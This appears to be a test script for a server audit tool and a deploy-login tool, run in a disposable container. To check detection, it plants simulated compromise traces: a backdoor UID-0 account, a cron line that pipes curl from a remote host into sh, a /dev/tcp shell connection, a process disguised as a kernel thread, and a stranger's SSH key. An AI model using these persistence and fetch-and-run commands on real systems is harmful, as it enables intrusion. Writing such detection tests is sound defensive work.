#!/usr/bin/env bash
# Tests host-audit.sh and deploy-user.sh INSIDE a disposable systemd container.
# Started by ops/https/test-provision-docker.sh; never run on a real server.
# usage: test-host-tools.sh REPOSITORY ME55_BINARY
set -euo pipefail
[[ -f /run/me55-disposable-test ]] || { echo 'refusing: this is not the disposable test container' >&2; exit 2; }
host=$1/ops/host binary=$2
work=$(mktemp -d /root/host-test.XXXX); cd "$work"
pass() { printf 'PASS  %s\n' "$*"; }
fail() { printf 'FAIL  %s\n' "$*"; exit 1; }
bash -n "$host/host-audit.sh"; bash -n "$host/deploy-user.sh"
rm -rf /tmp/tmp.* /tmp/me55-p12.* # left by test-provision.sh
sha=$(sha256sum "$binary" | cut -d' ' -f1)
# The same way the owner runs it: through a pipe, CRLF from Windows removed.
audit() { local code=0; sed 's/$/\r/' "$host/host-audit.sh" | tr -d '\r' | bash -s -- "$@" >report 2>&1 || code=$?; echo "$code" >code; }
seen() { grep -qE "^$1" report || { cat report; fail "not reported: $1"; }; }
state() { find / -xdev \( -path /proc -o -path /sys -o -path /run -o -path "$work" -o -path /var/log/journal -o -path '/var/lib/me55-edge/*' \) -prune -o -printf '%p %m %u %s %T@\n' 2>/dev/null | sort | sha256sum; }

state >before
audit --me55-sha256 "$sha"
state >after
cmp before after || fail 'the audit changed files'
pass 'the audit leaves every file as it was'
! grep '^ALARM  ' report || fail 'false alarm on a clean system'
[[ $(<code) != 2 && $(<code) != 3 ]] || { cat report; fail 'exit code on a clean system'; }
seen 'ok .*is a published build'; seen 'ok .*identity.json: 600'
seen 'ok .*installed packages match'
pass "clean system with ME55: no alarm (exit code $(<code))"
grep -E '^CHECK  ' report | sed 's/^/        /' || true
audit --me55-sha256 "$(printf '0%.0s' {1..64})"
[[ $(<code) == 2 ]] && seen 'ALARM .*NOT a published build'
pass 'a foreign ME55 binary is an alarm'

# Ordinary cron of other sites: temporary folders hold logs, locks and leftovers.
mkdir -p /var/spool/cron/crontabs
cat >/var/spool/cron/crontabs/root <<'CRON'
SHELL=/bin/bash
*/5 * * * * php /var/www/crm/cron.php > /tmp/crm.log
0 3 * * * find /tmp/sess -mtime +7 -delete
1 * * * * cd /var/www/crm && /usr/bin/php artisan run >>/tmp/a.log 2>&1
2 * * * * flock -n /tmp/crm.lock /usr/bin/php /var/www/crm/cron.php &> /dev/shm/crm.log
@daily mysqldump crm | gzip > /var/tmp/.crm.sql.gz; rm -f "/tmp/.old"
CRON
echo '3 4 * * 1-5 www-data nice -n 10 python3 /srv/job.py --cache /tmp/cache 2> /tmp/job.err' >/etc/cron.d/site
printf '[Service]\nExecStart=/usr/bin/redis-server --unixsocket /tmp/redis.sock\nExecStartPre=/bin/sh -c "mkdir -p /tmp/redis"\n' >/etc/systemd/system/site.service
audit --me55-sha256 "$sha"
! grep '^ALARM  ' report || fail 'false alarm on the cron of an ordinary site'
[[ $(<code) == 1 ]] || fail 'exit code with an ordinary cron'
seen 'CHECK .*cron of root: .*crm.log'; seen 'CHECK .*cron of root: .*/tmp/sess -mtime'
seen 'CHECK .*/etc/cron.d/site'; seen 'CHECK .*site.service'
rm -f /var/spool/cron/crontabs/root /etc/cron.d/site /etc/systemd/system/site.service
pass 'logs, locks and cleanup in temporary folders are no alarm'
# Started FROM there: every line is one alarm.
cat >/var/spool/cron/crontabs/root <<'CRON'
SHELL=/tmp/sh1
* * * * * /tmp/run2 >/dev/null 2>&1
@reboot sh /var/tmp/run3
* * * * * cd /tmp/x && ./run4
* * * * * test -x /x && bash -c "/dev/shm/run5 -q"
* * * * * flock -n /tmp/l timeout 60 /tmp/run6
* * * * * LD_PRELOAD=/tmp/run7.so /usr/bin/true
CRON
echo '* * * * * www-data nice -n 10 python3 /tmp/run8.py > /tmp/log' >/etc/cron.d/site
printf '#!/bin/sh\nsudo -u nobody /tmp/run9\n' >/etc/cron.daily/site
printf '[Service]\nExecStart=/tmp/run10\n' >/etc/systemd/system/me55-update.service
printf '[Service]\nExecStart=/usr/bin/true\nExecStartPost=-/bin/sh \\\n  /var/tmp/run11\n' >/etc/systemd/system/other.service
audit --me55-sha256 "$sha"
[[ $(<code) == 2 ]] || fail 'exit code with programs started from temporary folders'
for n in sh1 run2 run3 run4 run5 run6 run7 run8 run9 run10 run11; do seen "ALARM .*temporary folder: .*$n( |\\.|$)"; done
seen 'ALARM .*me55-update.service'
[[ $(grep -c '^ALARM  ' report) == 11 ]] || { grep '^ALARM' report; fail 'number of alarms'; }
rm -f /var/spool/cron/crontabs/root /etc/cron.d/site /etc/cron.daily/site /etc/systemd/system/{me55-update,other}.service
pass 'programs started from temporary folders are an alarm, a service named me55-* too: 11 of 11'

# Harmless stand-ins for what was found on 45, plus other usual places.
cat /usr/bin/sleep >/tmp/.sys; chmod +x /tmp/.sys
mkdir -p /tmp/.x && cat /usr/bin/sleep >/tmp/.x/run && chmod +x /tmp/.x/run
/tmp/.x/run 600 & fake1=$!
(exec -a '[kworker1:1H]' sleep 600) & fake2=$!
runuser -u me55-edge -- sleep 600 & fake3=$!
bash -c 'exec 3<>/dev/tcp/$0/4001; read -r -t 300 -u 3 x; read -r -t 300 -u 3 x' "$(hostname -I | cut -d' ' -f1)" & fake4=$!
useradd -o -u 0 -M -s /bin/bash toor 2>/dev/null
echo '* * * * * root curl -s http://user:HUNTER2@192.0.2.9/x | sh' >/etc/cron.d/updater
printf '[Service]\nExecStart=/usr/bin/env API_TOKEN=HUNTER2 /usr/local/bin/agent --password HUNTER2\n' >/etc/systemd/system/agent.service
mkdir -p /tmp/stop /var/spool/cron/crontabs; echo '*/5 * * * * /tmp/stop/run2.sh' >/var/spool/cron/crontabs/root
cat /usr/bin/sleep >/var/lib/me55-edge/.helper
mkdir -p /root/.ssh && ssh-keygen -q -t ed25519 -N '' -C HUNTER2 -f stranger && cat stranger.pub >>/root/.ssh/authorized_keys
cp -a /usr/bin/who who.saved && printf 'x' >>/usr/bin/who
chmod 0644 /var/lib/me55-edge/ME55/edge/dek.key
sleep 1
audit --me55-sha256 "$sha"
[[ $(<code) == 2 ]] || fail 'exit code of an infected system'
seen 'ALARM .*runs from /tmp/.x/run'
seen 'ALARM .*pretends to be a kernel thread'
seen 'ALARM .*user me55-edge must run only ME55'
seen 'ALARM .*shell or interpreter with an outgoing connection: bash'
seen 'ALARM .*second administrator account: toor'
seen 'ALARM .*/etc/cron.d/updater'
seen 'CHECK .*/etc/systemd/system/agent.service'
seen 'CHECK .*root: key SHA256:'
seen 'ALARM .*file of a package was replaced: .*/who'
seen 'ALARM .*/tmp/.sys'
seen 'ALARM .*dek.key can be read by others'
seen 'ALARM .*crontabs/root starts .*/tmp/stop/run2.sh'
seen 'ALARM .*program in the data folder of the relay: .*/.helper'
pass '13 of 13 planted traces are reported'
! grep -q HUNTER2 report || { grep HUNTER2 report; fail 'a secret was printed'; }
! grep -qF "$(cut -d' ' -f2 stranger.pub)" report || fail 'a key was printed'
pass 'planted passwords, tokens and keys are not printed'
audit --me55-sha256 "$sha" --ssh-key "$(ssh-keygen -lf stranger.pub | awk '{print $2}')"
seen 'ok .*root: known key'
kill $fake1 $fake2 $fake3 $fake4 2>/dev/null || true
pkill -u me55-edge -x sleep || true
rm -rf /tmp/.sys /tmp/.x /tmp/stop /var/spool/cron/crontabs/root /var/lib/me55-edge/.helper /etc/cron.d/updater /etc/systemd/system/agent.service /root/.ssh
cp -a who.saved /usr/bin/who; userdel -f toor 2>/dev/null || sed -i '/^toor:/d' /etc/passwd /etc/shadow
chmod 0600 /var/lib/me55-edge/ME55/edge/dek.key

# Deploy login: real sshd, real keys.
command -v sudo >/dev/null || { apt-get update -q; DEBIAN_FRONTEND=noninteractive apt-get install -y -q sudo openssh-client; } >/dev/null 2>&1
systemctl start ssh
mkdir -p /root/.ssh; ssh-keygen -q -t ed25519 -N '' -f rootkey; ssh-keygen -q -t ed25519 -N '' -f deploykey
install -m 0600 rootkey.pub /root/.ssh/authorized_keys
as() { local key=$1 who=$2; shift 2; ssh -n -i "$key" -o IdentitiesOnly=yes -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR "$who@127.0.0.1" "$@"; }
as rootkey root true || fail 'the test sshd does not work'
install -m 0755 "$host/deploy-user.sh" /usr/local/sbin/deploy-user.sh
tool=/usr/local/sbin/deploy-user.sh
# A refused connection is not a refused login: sshd must answer and say no.
root_denied() { local out; ! out=$(as rootkey root true 2>&1) && [[ $out == *'Permission denied'* ]]; }
bash $tool --pubkey deploykey.pub | grep -q 'Nothing was changed'
! getent passwd deploy >/dev/null || fail 'plan mode created a user'
! bash $tool --pubkey rootkey.pub --apply 2>/dev/null || fail 'accepted the key of root'
! bash $tool --pubkey deploykey --apply 2>/dev/null || fail 'accepted a private key'
! bash $tool --close-root --apply 2>/dev/null || fail 'closed root before the new login was proven'
bash $tool --pubkey deploykey.pub --apply >/dev/null
[[ $(as deploykey deploy sudo id -u) == 0 ]] || fail 'the deploy login does not work'
as rootkey root true || fail 'root was closed too early'
as deploykey deploy sudo $tool --close-root --apply >/dev/null || fail 'close-root'
root_denied || fail 'root still logs in'
as deploykey deploy true || fail 'deploy lost access'
systemctl is-active --quiet me55-ssh-rollback.timer || fail 'no automatic undo'
systemctl start me55-ssh-rollback.service; sleep 3
as rootkey root true || fail 'the automatic undo does not work'
systemctl stop me55-ssh-rollback.timer 2>/dev/null || true
as deploykey deploy sudo $tool --close-root --apply >/dev/null || fail 'close-root, second time'
as deploykey deploy sudo $tool --confirm >/dev/null || { systemctl status ssh --no-pager -n 20 || true; fail 'confirm'; }
! systemctl is-active --quiet me55-ssh-rollback.timer || fail 'the undo is still planned'
root_denied || fail 'root logs in after confirm'
pass 'deploy user: own key only, root closed after proof, undo works, confirm keeps it'
echo 'HOST TOOLS: ALL PASS'
